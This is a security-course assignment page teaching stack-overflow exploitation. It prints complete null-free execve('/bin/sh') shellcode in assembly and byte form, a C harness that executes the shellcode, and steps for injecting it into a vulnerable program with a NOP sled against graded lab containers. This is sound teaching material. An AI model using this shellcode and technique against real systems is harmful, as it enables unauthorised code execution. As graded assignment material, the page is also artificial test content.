---
kind: assignment
order: 2
title: "Task 2: Arbitrary code execution"
navLabel: "Task 2 · Arbitrary code execution"
summary: "Craft shellcode and execute it through the vulnerable program."
estimatedMinutes: 120
points: 2
files:
  - id: overflow-source
    path: assets/src/vuln_progs/overflow.c
    language: C
    preview: true
  - id: overflow-makefile
    path: assets/src/vuln_progs/Makefile
    language: Makefile
    preview: true
---

How about creating a more advanced payload — some arbitrary code that we want to execute — and passing it to the vulnerable program we created earlier?

Could we redirect the execution flow to our own code?
That would mean running our code inside another program.
This is exactly what the earliest exploits did.

**Ultimately, the goal is to transform our custom code into the format in which it appears in memory during CPU execution, so that the computer can execute it like any other code.**

For clarity, we can draft the payload in C/C++.
After that, this code should be translated into machine code by hand.
We avoid auto-generating the assembly from a compiled binary for the reasons noted later.
The resulting machine code can then be combined with other instructions to complete the payload.

A well-known white paper on this approach was written by Aleph One [^1].

For a deeper understanding, consider the previously cited book and the following blog articles.

- https://0x00sec.org/t/linux-shellcoding-part-1-0/289
- https://dhavalkapil.com/blogs/Shellcode-Injection/
- http://hackoftheday.securitytube.net/2013/04/demystifying-execve-shellcode-stack.html

## A) Crafting the payload

Let's take a look into the following C code:

```c line-numbers
#include <unistd.h>

int main() {
        char *args[2];
        args[0] = "/bin/sh";
        args[1] = NULL;
        execve(args[0], args, NULL);
}
```

We can compile the code and run it. It spawns a shell `/bin/sh`.

```bash
gcc -o shell shell.c
./shell
exit
```

If we take a look at the generated machine code with `objdump -D shell`, we see that the binary is quite large and **also contains many null bytes (`0x00`)**.
Our shellcode usually cannot contain null bytes, because the vulnerability is typically in a string function, as it is here.
For example, `strcpy` stops copying at a null byte.

Null bytes can also cause problems in many other situations.

As a result, we need to write the above functionality without null bytes.
We could get the following 32-bit assembly:

```asm line-numbers
global _start

section .text
_start:

xor eax, eax ; Generate Zeros
push eax ; Zero to stack
push 0x68732f6e ;
push 0x69622f2f ; //bin/sh to stack as reversed (hs/nib//)



mov ebx, esp ; Make EBX point to //bin/sh on the Stack using ESP

; PUSH 0x00000000 using EAX and point EDX to it using ESP

push eax
mov edx, esp

; PUSH Address of //bin/sh on the Stack and make ECX point to it using ESP

push ebx
mov ecx, esp

; EAX = 0, Let's move 11 into AL to avoid nulls in the Shellcode

mov al, 11
int 0x80
```

We can compile and link it as a 32-bit binary.

```bash
nasm -f elf32 shell.asm
ld  -m elf_i386 shell.o -o shell
```

Now if you check the machine code with `objdump -D shell`, you can see that it is free of null bytes and contains only the `_start` symbol.

```asm line-numbers
objdump -D shell

shell:     file format elf32-i386


Disassembly of section .text:

08049000 <_start>:
 8049000:       31 c0                   xor    %eax,%eax
 8049002:       50                      push   %eax
 8049003:       68 6e 2f 73 68          push   $0x68732f6e
 8049008:       68 2f 2f 62 69          push   $0x69622f2f
 804900d:       89 e3                   mov    %esp,%ebx
 804900f:       50                      push   %eax
 8049010:       89 e2                   mov    %esp,%edx
 8049012:       53                      push   %ebx
 8049013:       89 e1                   mov    %esp,%ecx
 8049015:       b0 0b                   mov    $0xb,%al
 8049017:       cd 80                   int    $0x80
```

The second column shows the machine code for the assembly instructions, in hexadecimal.

For a first task, take these machine code pieces, combine them, and test their execution in a C program.
You can look at the blogs listed above for a more detailed explanation.

The test program could be the following, for example:

```c line-numbers
#include <stdio.h>
#include <string.h>

int main(void)
{
    char shellcode[] = "<your shellcode>";
    void(*fp) (void);
    fp = (void *)&shellcode;
    fp();
}
```

Compile the test program with the correct compiler flags and run the shellcode.

> _**Provide the commands for compiling the program, the source code of the test C program with shellcode, and a screenshot when you successfully open a shell by executing the shellcode.**_

## B) Executing the payload in another program

In Task 1 we figured out that we can redirect the execution flow to a specific address by overflowing the stack so that the instruction pointer is altered.
We did that by executing a function that was never normally called.

With this information, we now have:

- We have new machine code from the previous part and we could store it somewhere, preferably in our program's memory space.
- We could redirect the execution flow into this machine code
- As a result, we could execute arbitrary code in another program!

We can try to do this as in the first task: using `gdb` and `python` to generate the payload.

We need to solve the following problems:

- Can the shellcode fit into the `buffer` variable? Maybe we can adjust its size — or simply place the shellcode _after_ everything else, since the stack grows downwards and only the current stack frame needs to stay intact for the program to work?
- What is the address of the shellcode? Can we widen the target range and improve our odds by using the `NOP` instruction as a so-called NOP sled?

The flow is the following:

```mermaid
flowchart LR
    A[Program receives input] --> B[Buffer overflows]
    B --> C[Alter instruction pointer]
    C --> D[Execution jumps to shellcode or NOP instruction]
    D --> E[Shellcode executed from 'buffer' variable]
    E -- Shell opens --> A
```

Consult the previously mentioned materials if you get stuck.

> _**1. First, you need to open a shell by executing the shellcode in the provided sample program, inside `gdb`. Adjust the padding, find the correct memory address and run the shellcode! Provide the command and screenshot when it succeeds. Explain how you obtained the memory address and the logic of your command.**_

> _**2. Second, let's run the same shellcode with `pwntools`, outside of the debugger. You will have to brute force the address, but it should be quite close to the one you found in `gdb`. Return your code and a screenshot of the success. Briefly explain what you had to do.**_

Make sure to disable ASLR, and remember to work with raw bytes instead of encoded strings — for example, use the following instead of `print` when generating payloads with Python 3:

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"payload")'
```

A NOP sled can also help significantly with hitting the correct memory address.

> [!NOTE]
> The external grading system grades this whole task automatically at once. It uses the container targets that [docker/README.md](../readings/remote-targets/) describes. You can build the same targets and test your exploit locally before you submit it. Each target is a network service, and it prints the flag when your exploit succeeds. You can prepare with those containers before the external system becomes public. The remote system leaks the stack address, and you need to use that address as base for implementing your exploit.

[^1]: [Smashing The Stack For Fun And Profit](http://phrack.org/issues/49/14.html)
